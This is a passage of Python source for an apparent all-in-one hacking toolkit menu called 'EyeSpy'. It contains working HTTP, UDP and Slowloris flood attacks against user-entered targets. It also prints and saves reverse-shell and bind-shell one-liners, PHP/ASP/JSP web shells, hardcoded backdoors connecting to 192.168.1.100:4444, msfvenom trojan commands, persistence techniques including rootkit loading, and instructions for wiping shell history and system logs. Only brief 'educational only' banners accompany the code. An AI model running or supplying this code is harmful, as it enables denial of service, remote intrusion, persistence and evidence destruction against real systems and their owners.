        interface = input(f"{Colors.YELLOW}[?] Enter interface: {Colors.END}").strip()
        
        print(f"\n{Colors.BLUE}[*] Starting ferret...{Colors.END}")
        cmd = ["sudo", "ferret", "-i", interface]
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Stopped{Colors.END}")
        
        self.pause()
    
    def forensics(self):
        """Forensics tools menu"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               FORENSICS TOOLS                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        print(f"{Colors.YELLOW}[!] This feature is under construction{Colors.END}")
        self.pause()
    
    def stress_testing(self):
        """Stress testing menu"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               STRESS TESTING                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        menu = f"""
{Colors.GREEN}[1]{Colors.END} HTTP Flood
{Colors.GREEN}[2]{Colors.END} Slowloris
{Colors.GREEN}[3]{Colors.END} UDP Flood
{Colors.GREEN}[4]{Colors.END} SYN Flood
{Colors.GREEN}[5]{Colors.END} ICMP Flood
{Colors.GREEN}[6]{Colors.END} Back to Main Menu
{Colors.YELLOW}
EyeSpy@stress:~$ {Colors.END}"""
        
        choice = input(menu).strip()
        
        if choice == '1':
            self.http_flood()
        elif choice == '2':
            self.slowloris()
        elif choice == '3':
            self.udp_flood()
        elif choice == '4':
            self.syn_flood()
        elif choice == '5':
            self.icmp_flood()
        elif choice == '6':
            pass
        else:
            print(f"{Colors.RED}[!] Invalid option{Colors.END}")
            time.sleep(1)
    
    def http_flood(self):
        """HTTP flood test"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               HTTP Flood                     │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target URL: {Colors.END}").strip()
        
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        threads = input(f"{Colors.YELLOW}[?] Number of threads (default 10): {Colors.END}").strip() or "10"
        duration = input(f"{Colors.YELLOW}[?] Duration in seconds (default 10): {Colors.END}").strip() or "10"
        
        print(f"\n{Colors.YELLOW}[!] This is for educational/testing purposes only{Colors.END}")
        print(f"{Colors.YELLOW}[!] Use only on your own servers{Colors.END}\n")
        
        def flood():
            import requests
            end = time.time() + int(duration)
            count = 0
            while time.time() < end:
                try:
                    requests.get(target, timeout=1)
                    count += 1
                except:
                    pass
            print(f"{Colors.GREEN}[✓] Sent {count} requests{Colors.END}")
        
        print(f"{Colors.BLUE}[*] Starting HTTP flood for {duration} seconds...{Colors.END}")
        
        for _ in range(int(threads)):
            threading.Thread(target=flood).start()
        
        time.sleep(int(duration))
        
        self.pause()
    
    def slowloris(self):
        """Slowloris attack"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Slowloris                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 80): {Colors.END}").strip() or "80"
        
        print(f"{Colors.YELLOW}[!] Educational only - use on your own servers{Colors.END}")
        print(f"{Colors.BLUE}[*] Starting Slowloris...{Colors.END}")
        
        # Simple Slowloris implementation
        sockets = []
        for i in range(100):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((target, int(port)))
                s.send(f"GET /?{i} HTTP/1.1\r\n".encode())
                s.send(f"Host: {target}\r\n".encode())
                sockets.append(s)
            except:
                pass
        
        print(f"{Colors.GREEN}[✓] Created {len(sockets)} connections{Colors.END}")
        
        try:
            while True:
                for s in sockets:
                    try:
                        s.send("X-a: 1\r\n".encode())
                    except:
                        sockets.remove(s)
                time.sleep(10)
        except KeyboardInterrupt:
            for s in sockets:
                s.close()
            print(f"\n{Colors.GREEN}[✓] Attack stopped{Colors.END}")
        
        self.pause()
    
    def udp_flood(self):
        """UDP flood test"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               UDP Flood                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port: {Colors.END}").strip()
        
        if not target or not port:
            print(f"{Colors.RED}[!] Target and port required{Colors.END}")
            self.pause()
            return
        
        duration = input(f"{Colors.YELLOW}[?] Duration in seconds (default 5): {Colors.END}").strip() or "5"
        
        print(f"{Colors.YELLOW}[!] Educational only - use on your own servers{Colors.END}\n")
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        packet = random._urandom(1024)
        
        end = time.time() + int(duration)
        count = 0
        
        print(f"{Colors.BLUE}[*] Sending UDP packets for {duration} seconds...{Colors.END}")
        
        while time.time() < end:
            try:
                sock.sendto(packet, (target, int(port)))
                count += 1
            except:
                pass
        
        print(f"{Colors.GREEN}[✓] Sent {count} packets{Colors.END}")
        sock.close()
        
        self.pause()
    
    def syn_flood(self):
        """SYN flood test"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SYN Flood                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] Requires raw sockets (root){Colors.END}")
        print(f"{Colors.YELLOW}[!] Use hping3 instead: hping3 -S --flood -p 80 {Colors.END}")
        
        self.pause()
    
    def icmp_flood(self):
        """ICMP flood test"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               ICMP Flood                     │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        duration = input(f"{Colors.YELLOW}[?] Duration in seconds (default 5): {Colors.END}").strip() or "5"
        
        print(f"{Colors.YELLOW}[!] Educational only - use on your own servers{Colors.END}\n")
        
        end = time.time() + int(duration)
        count = 0
        
        print(f"{Colors.BLUE}[*] Sending ICMP packets for {duration} seconds...{Colors.END}")
        
        if shutil.which("ping"):
            cmd = ["ping", "-f", "-c", "10000", target]
            subprocess.run(cmd)
        else:
            print(f"{Colors.RED}[!] ping not available{Colors.END}")
        
        self.pause()
    
    def password_attacks(self):
        """Password attacks menu"""
        self.maintaining_access()
    
    def wireless_testing(self):
        """Wireless testing menu"""
        self.wireless_attacks()
    
    def sniffing_spoofing_alt(self):
        """Alternative sniffing menu"""
        self.sniffing_spoofing()
    
    def post_exploitation(self):
        """Post exploitation menu"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               POST EXPLOITATION              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        menu = f"""
{Colors.GREEN}[1]{Colors.END} Privilege Escalation
{Colors.GREEN}[2]{Colors.END} Lateral Movement
{Colors.GREEN}[3]{Colors.END} Persistence
{Colors.GREEN}[4]{Colors.END} Data Exfiltration
{Colors.GREEN}[5]{Colors.END} Covering Tracks
{Colors.GREEN}[6]{Colors.END} Back to Main Menu
{Colors.YELLOW}
EyeSpy@post:~$ {Colors.END}"""
        
        choice = input(menu).strip()
        
        if choice == '1':
            self.privilege_escalation()
        elif choice == '2':
            self.lateral_movement()
        elif choice == '3':
            self.persistence()
        elif choice == '4':
            self.data_exfil()
        elif choice == '5':
            self.covering_tracks()
        elif choice == '6':
            pass
        else:
            print(f"{Colors.RED}[!] Invalid option{Colors.END}")
            time.sleep(1)
    
    def maintaining_access(self):
        """Maintaining access menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│           MAINTAINING ACCESS                 │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 10                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} Netcat Listener
{Colors.GREEN}[02]{Colors.END} Reverse Shell Generator
{Colors.GREEN}[03]{Colors.END} Bind Shell Generator
{Colors.GREEN}[04]{Colors.END} Web Shell Generator
{Colors.GREEN}[05]{Colors.END} Persistence Methods
{Colors.GREEN}[06]{Colors.END} Backdoor Creation
{Colors.GREEN}[07]{Colors.END} Trojan Generators
{Colors.GREEN}[08]{Colors.END} Rootkit Information
{Colors.GREEN}[09]{Colors.END} SSH Backdoor
{Colors.GREEN}[10]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@maintain:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.netcat_listener()
            elif choice == '2' or choice == '02':
                self.reverse_shell()
            elif choice == '3' or choice == '03':
                self.bind_shell()
            elif choice == '4' or choice == '04':
                self.web_shell()
            elif choice == '5' or choice == '05':
                self.persistence()
            elif choice == '6' or choice == '06':
                self.backdoor_create()
            elif choice == '7' or choice == '07':
                self.trojan_gen()
            elif choice == '8' or choice == '08':
                self.rootkit_info()
            elif choice == '9' or choice == '09':
                self.ssh_backdoor()
            elif choice == '10':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def netcat_listener(self):
        """Netcat listener"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Netcat Listener                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("nc"):
            print(f"{Colors.RED}[!] Netcat not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install netcat{Colors.END}")
            self.pause()
            return
        
        port = input(f"{Colors.YELLOW}[?] Enter port to listen on: {Colors.END}").strip()
        
        if not port:
            print(f"{Colors.RED}[!] No port specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}Netcat options:{Colors.END}")
        print("  1. Basic listener")
        print("  2. Verbose listener")
        print("  3. Persistent listener")
        
        opt = input(f"\n{Colors.YELLOW}[?] Choose option (1-3): {Colors.END}").strip()
        
        if opt == '1':
            cmd = ["nc", "-lvp", port]
        elif opt == '2':
            cmd = ["nc", "-lvnp", port]
        elif opt == '3':
            cmd = ["nc", "-lvnp", port, "-k"]
        else:
            cmd = ["nc", "-lvnp", port]
        
        print(f"\n{Colors.BLUE}[*] Starting netcat listener on port {port}...{Colors.END}")
        print(f"{Colors.YELLOW}[!] Press Ctrl+C to stop{Colors.END}\n")
        
        try:
            subprocess.run(cmd)
        except KeyboardInterrupt:
            print(f"\n{Colors.GREEN}[✓] Listener stopped{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def reverse_shell(self):
        """Reverse shell generator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Reverse Shell                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        ip = input(f"{Colors.YELLOW}[?] Your IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Port: {Colors.END}").strip()
        
        if not ip or not port:
            print(f"{Colors.RED}[!] IP and port required{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.GREEN}Bash:{Colors.END}")
        print(f"bash -i >& /dev/tcp/{ip}/{port} 0>&1")
        
        print(f"\n{Colors.GREEN}Python:{Colors.END}")
        print(f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'")
        
        print(f"\n{Colors.GREEN}Python3:{Colors.END}")
        print(f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'")
        
        print(f"\n{Colors.GREEN}PHP:{Colors.END}")
        print(f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'")
        
        print(f"\n{Colors.GREEN}Perl:{Colors.END}")
        print(f"perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'")
        
        print(f"\n{Colors.GREEN}Ruby:{Colors.END}")
        print(f"ruby -rsocket -e'f=TCPSocket.open(\"{ip}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'")
        
        print(f"\n{Colors.GREEN}Netcat:{Colors.END}")
        print(f"nc -e /bin/sh {ip} {port}")
        
        print(f"\n{Colors.GREEN}Netcat (no -e):{Colors.END}")
        print(f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f")
        
        print(f"\n{Colors.GREEN}PowerShell:{Colors.END}")
        print(f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command $c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + 'PS ' + (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()}};$c.Close()")
        
        print(f"\n{Colors.GREEN}Java:{Colors.END}")
        print(f"r = Runtime.getRuntime()")
        print(f"p = r.exec([\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/{ip}/{port};cat <&5 | while read line; do $line 2>&5 >&5; done\"] as String[])")
        print(f"p.waitFor()")
        
        save = input(f"\n{Colors.YELLOW}[?] Save to file? (y/n): {Colors.END}").strip().lower()
        if save == 'y':
            filename = input(f"{Colors.YELLOW}[?] Enter filename: {Colors.END}").strip()
            with open(filename, 'w') as f:
                f.write(f"Reverse Shell for {ip}:{port}\n\n")
                f.write("Bash:\n")
                f.write(f"bash -i >& /dev/tcp/{ip}/{port} 0>&1\n\n")
                f.write("Python:\n")
                f.write(f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'\n")
            print(f"{Colors.GREEN}[✓] Saved to {filename}{Colors.END}")
        
        self.pause()
    
    def bind_shell(self):
        """Bind shell generator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Bind Shell                     │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        port = input(f"{Colors.YELLOW}[?] Port: {Colors.END}").strip()
        
        if not port:
            print(f"{Colors.RED}[!] Port required{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.GREEN}Netcat (listener):{Colors.END}")
        print(f"nc -lvnp {port}")
        
        print(f"\n{Colors.GREEN}Python Bind Shell:{Colors.END}")
        print(f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind((\"0.0.0.0\",{port}));s.listen(1);c,addr=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'")
        
        print(f"\n{Colors.GREEN}Python3 Bind Shell:{Colors.END}")
        print(f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind((\"0.0.0.0\",{port}));s.listen(1);c,addr=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2));subprocess.call([\"/bin/sh\",\"-i\"])'")
        
        print(f"\n{Colors.GREEN}Netcat Bind Shell (target):{Colors.END}")
        print(f"nc -lvnp {port} -e /bin/bash")
        
        print(f"\n{Colors.GREEN}Netcat (no -e):{Colors.END}")
        print(f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -lvnp {port} >/tmp/f")
        
        save = input(f"\n{Colors.YELLOW}[?] Save to file? (y/n): {Colors.END}").strip().lower()
        if save == 'y':
            filename = input(f"{Colors.YELLOW}[?] Enter filename: {Colors.END}").strip()
            with open(filename, 'w') as f:
                f.write(f"Bind Shell on port {port}\n\n")
                f.write("Python:\n")
                f.write(f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind((\"0.0.0.0\",{port}));s.listen(1);c,addr=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'\n")
            print(f"{Colors.GREEN}[✓] Saved to {filename}{Colors.END}")
        
        self.pause()
    
    def web_shell(self):
        """Web shell generator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Web Shell                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}PHP Web Shell (simple):{Colors.END}")
        print('''
<?php
if(isset($_GET['cmd'])){
    system($_GET['cmd']);
}
?>
''')
        
        print(f"{Colors.GREEN}PHP Web Shell (advanced):{Colors.END}")
        print('''
<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
}
?>
''')
        
        print(f"{Colors.GREEN}ASP Web Shell:{Colors.END}")
        print('''
<%
Dim oS
On Error Resume Next
Set oS = Server.CreateObject("WSCRIPT.SHELL")
Call oS.Run("cmd.exe /c " & Request.QueryString("cmd"), 0, False)
%>
''')
        
        print(f"{Colors.GREEN}ASPX Web Shell:{Colors.END}")
        print('''
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e)
{
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request.QueryString["cmd"];
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
}
</script>
''')
        
        print(f"{Colors.GREEN}JSP Web Shell:{Colors.END}")
        print('''
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = reader.readLine()) != null) {
        out.println(line);
    }
}
%>
''')
        
        print(f"{Colors.GREEN}Python Web Shell (CGI):{Colors.END}")
        print('''
#!/usr/bin/env python3
import cgi
import subprocess

print("Content-Type: text/html")
print()

form = cgi.FieldStorage()
cmd = form.getvalue("cmd")
if cmd:
    result = subprocess.getoutput(cmd)
    print(f"<pre>{result}</pre>")
else:
    print("<form method='get'>")
    print("Command: <input type='text' name='cmd'>")
    print("<input type='submit' value='Execute'>")
    print("</form>")
''')
        
        save = input(f"\n{Colors.YELLOW}[?] Save PHP shell? (y/n): {Colors.END}").strip().lower()
        if save == 'y':
            filename = input(f"{Colors.YELLOW}[?] Enter filename (e.g., shell.php): {Colors.END}").strip()
            with open(filename, 'w') as f:
                f.write('<?php system($_GET["cmd"]); ?>')
            print(f"{Colors.GREEN}[✓] Saved to {filename}{Colors.END}")
        
        self.pause()
    
    def persistence(self):
        """Persistence methods"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Persistence Methods            │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Windows Persistence:{Colors.END}")
        print('''
Registry Run Key:
  reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "Updater" /t REG_SZ /d "C:\\path\\to\\payload.exe" /f

Registry RunOnce:
  reg add "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce" /v "Updater" /t REG_SZ /d "C:\\path\\to\\payload.exe" /f

Startup Folder:
  copy payload.exe "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"

Scheduled Task:
  schtasks /create /tn "Updater" /tr "C:\\path\\to\\payload.exe" /sc daily /st 09:00

WMI Persistence:
  wmic /namespace:\\\\root\\subscription PATH __EventFilter CREATE Name="Updater", EventNameSpace="root\\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"

Service Creation:
  sc create Updater binPath= "C:\\path\\to\\payload.exe" start= auto
''')
        
        print(f"{Colors.GREEN}Linux Persistence:{Colors.END}")
        print('''
Cron Job:
  (crontab -l 2>/dev/null; echo "@reboot /path/to/payload") | crontab -

SSH Authorized Keys:
  echo "ssh-rsa AAA..." >> ~/.ssh/authorized_keys

Systemd Service:
  [Unit]
  Description=Updater Service
  [Service]
  ExecStart=/path/to/payload
  Restart=always
  [Install]
  WantedBy=multi-user.target

.bashrc / .profile:
  echo "/path/to/payload &" >> ~/.bashrc

LD_PRELOAD:
  echo "/path/to/malicious.so" > /etc/ld.so.preload

Kernel Module:
  insmod rootkit.ko
''')
        
        print(f"{Colors.GREEN}Cross-Platform:{Colors.END}")
        print('''
SSH Backdoor:
  ln -sf /usr/sbin/sshd /tmp/sshd; /tmp/sshd -oPort=2222

Web Shell:
  echo "<?php system($_GET['cmd']); ?>" > /var/www/html/shell.php

FTP Backdoor:
  echo "user:password" >> /etc/vsftpd/vsftpd.userlist
''')
        
        self.pause()
    
    def backdoor_create(self):
        """Backdoor creation"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Backdoor Creation              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.CYAN}Simple Python Backdoor:{Colors.END}")
        print('''
import socket,subprocess,os

s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.168.1.100",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
''')
        
        print(f"{Colors.CYAN}PHP Backdoor:{Colors.END}")
        print('''
<?php
$sock=fsockopen("192.168.1.100",4444);
exec("/bin/sh -i <&3 >&3 2>&3");
?>
''')
        
        print(f"{Colors.CYAN}Perl Backdoor:{Colors.END}")
        print('''
use Socket;
$i="192.168.1.100";
$p=4444;
socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));
if(connect(S,sockaddr_in($p,inet_aton($i)))){
    open(STDIN,">&S");
    open(STDOUT,">&S");
    open(STDERR,">&S");
    exec("/bin/sh -i");
};
''')
        
        self.pause()
    
    def trojan_gen(self):
        """Trojan generator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Trojan Generator               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.YELLOW}[!] Use msfvenom for payload generation:{Colors.END}")
        print("  msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f exe -o payload.exe")
        print("  msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf -o payload.elf")
        print("  msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -o payload.apk")
        print("  msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -o payload.php")
        print("  msfvenom -p python/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -o payload.py")
        
        self.pause()
    
    def rootkit_info(self):
        """Rootkit information"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Rootkit Information            │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Linux Rootkits:{Colors.END}")
        print("""
Diamorphine:
  https://github.com/m0nad/Diamorphine
  Features: hide processes, files, modules, SKEY support

Reptile:
  https://github.com/f0rb1dd3n/Reptile
  Features: LKM rootkit, reverse shell, port knocking

Beurk:
  https://github.com/unix-thrust/beurk
  Features: userland preload rootkit, credential stealing
""")
        
        print(f"{Colors.GREEN}Windows Rootkits:{Colors.END}")
        print("""
ZeroAccess:
  Kernel-mode rootkit, hides files/registry/processes

TDL4 (Alureon):
  MBR rootkit, infects boot sector

Stuxnet:
  Windows rootkit that targeted SCADA systems
""")
        
        print(f"{Colors.GREEN}Rootkit Detection:{Colors.END}")
        print("""
chkrootkit: http://www.chkrootkit.org/
rkhunter: http://rkhunter.sourceforge.net/
""")
        
        self.pause()
    
    def ssh_backdoor(self):
        """SSH backdoor"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SSH Backdoor                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}SSH Authorized Keys Backdoor:{Colors.END}")
        print('''
# On target machine, add your public key:
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ..." >> ~/.ssh/authorized_keys

# Then connect:
ssh user@target
''')
        
        print(f"{Colors.GREEN}SSH Wrapper Backdoor:{Colors.END}")
        print('''
# Replace SSH binary with backdoored version
# Example using sshd binary from another system

# Or use sshd with alternative port:
/usr/sbin/sshd -oPort=2222
''')
        
        print(f"{Colors.GREEN}SSH Connection Hijacking:{Colors.END}")
        print('''
# Steal SSH_AUTH_SOCK from other users
ls -la /tmp/ssh-*/
''')
        
        self.pause()
    
    def covering_tracks(self):
        """Covering tracks menu"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               COVERING TRACKS                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        menu = f"""
{Colors.GREEN}[1]{Colors.END} Clear Bash History
{Colors.GREEN}[2]{Colors.END} Clear Logs
{Colors.GREEN}[3]{Colors.END} Remove Evidence
{Colors.GREEN}[4]{Colors.END} Timestomp
{Colors.GREEN}[5]{Colors.END} Back to Main Menu
{Colors.YELLOW}
EyeSpy@cover:~$ {Colors.END}"""
        
        choice = input(menu).strip()
        
        if choice == '1':
            self.clear_history()
        elif choice == '2':
            self.clear_logs()
        elif choice == '3':
            self.remove_evidence()
        elif choice == '4':
            self.timestomp()
        elif choice == '5':
            pass
        else:
            print(f"{Colors.RED}[!] Invalid option{Colors.END}")
            time.sleep(1)
    
    def clear_history(self):
        """Clear bash history"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Clear Bash History             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Methods:{Colors.END}")
        print("""
history -c
echo "" > ~/.bash_history
ln -sf /dev/null ~/.bash_history
rm ~/.bash_history
unset HISTFILE
export HISTFILESIZE=0
export HISTSIZE=0
""")
        
        self.pause()
    
    def clear_logs(self):
        """Clear system logs"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Clear Logs                     │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Linux Logs:{Colors.END}")
        print("""
echo "" > /var/log/auth.log
echo "" > /var/log/syslog
echo "" > /var/log/messages
echo "" > /var/log/secure
echo "" > /var/log/wtmp
echo "" > /var/log/lastlog
echo "" > /var/log/btmp
""")
        
